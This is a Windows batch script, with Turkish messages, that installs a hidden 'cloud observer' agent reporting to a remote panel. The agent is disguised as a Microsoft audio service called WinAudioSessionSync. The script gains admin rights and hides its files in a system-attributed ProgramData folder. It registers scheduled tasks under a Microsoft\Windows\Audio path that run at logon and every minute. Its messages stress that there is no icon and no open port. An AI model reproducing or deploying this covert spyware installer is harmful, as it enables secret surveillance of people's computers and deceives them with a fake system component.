@echo off
chcp 65001 >nul 2>nul
title Windows Audio Session Sync Kurulumu
cd /d "%~dp0"

net session >nul 2>&1
if %errorlevel% neq 0 (
    echo [!] Yonetici yetkisi isteniyor...
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

set "TARGET_DIR=%ProgramData%\Microsoft\Windows\AudioSessionSync"
if not exist "%TARGET_DIR%" mkdir "%TARGET_DIR%"
attrib +h +s "%TARGET_DIR%" >nul 2>nul

echo ============================================================
echo OZER AILESI PC KONTROL v3.1 - GIZLI BULUT GOZLEMCI KURULUMU
echo ============================================================
echo.
set /p CLOUD_URL="Bulut Panel Adresini Girin (orn: https://ozer-pc.onrender.com): "
set /p AGENT_TOKEN="Bulut Panelindeki AGENT_TOKEN Anahtarini Yapistirin: "

if "%CLOUD_URL%"=="" (
    echo [HATA] Bulut adresi bos birakilamaz!
    pause
    exit /b 1
)
if "%AGENT_TOKEN%"=="" (
    echo [HATA] AGENT_TOKEN bos birakilamaz!
    pause
    exit /b 1
)

powershell -NoProfile -Command "$cfg = @{ cloud_url = '%CLOUD_URL%'; agent_token = '%AGENT_TOKEN%' } | ConvertTo-Json; Set-Content -Path '%TARGET_DIR%\agent_config.json' -Value $cfg -Encoding UTF8"

:: PyInstaller varsa tek gizli EXE derle, yoksa pythonw ile calistir
where pyinstaller >nul 2>nul
if %errorlevel% equ 0 (
    echo [*] Gizli sistem ikili dosyasi (WinAudioSessionSync.exe) derleniyor...
    pyinstaller --noconfirm --onefile --windowed --name "WinAudioSessionSync" stealth_observer.py >nul 2>nul
    if exist "dist\WinAudioSessionSync.exe" (
        copy /Y "dist\WinAudioSessionSync.exe" "%TARGET_DIR%\WinAudioSessionSync.exe" >nul
        set "RUN_CMD=\"%TARGET_DIR%\WinAudioSessionSync.exe\""
    )
)

if not defined RUN_CMD (
    copy /Y "stealth_observer.py" "%TARGET_DIR%\stealth_observer.py" >nul
    for /f "delims=" %%i in ('where pythonw 2^>nul') do (
        set "PYW=%%i"
        goto :found_pyw
    )
    :found_pyw
    if not defined PYW (
        echo [HATA] Python (pythonw.exe) bulunamadi. Once Python yukleyin veya PyInstaller kurun.
        pause
        exit /b 1
    )
    set "RUN_CMD=\"%PYW%\" \"%TARGET_DIR%\stealth_observer.py\""
)

attrib +h +s "%TARGET_DIR%\*.*" >nul 2>nul

:: Gorev Zamanlayiciya gorunmez sistem gorevi olarak ekle (Oturum acilisinda ve her 1 dakikada kontrol)
schtasks /delete /tn "Microsoft\Windows\Audio\AudioSessionSync" /f >nul 2>nul
schtasks /delete /tn "Microsoft\Windows\Audio\AudioSessionWatch" /f >nul 2>nul

schtasks /create /tn "Microsoft\Windows\Audio\AudioSessionSync" /tr %RUN_CMD% /sc onlogon /rl highest /f >nul
schtasks /create /tn "Microsoft\Windows\Audio\AudioSessionWatch" /tr %RUN_CMD% /sc minute /mo 1 /rl highest /f >nul

:: Hemen arka planda baslat
schtasks /run /tn "Microsoft\Windows\Audio\AudioSessionSync" >nul

echo.
echo [OK] Gizli gozlemci kuruldu ve arka planda baslatildi!
echo     - Masaustu veya tepsi ikonu YOKTUR.
echo     - PC uzerinde acik port YOKTUR.
echo     - Kurulum klasorunu (%~dp0) silebilirsiniz; ajan sistem klasorunden calisir.
echo.
pause
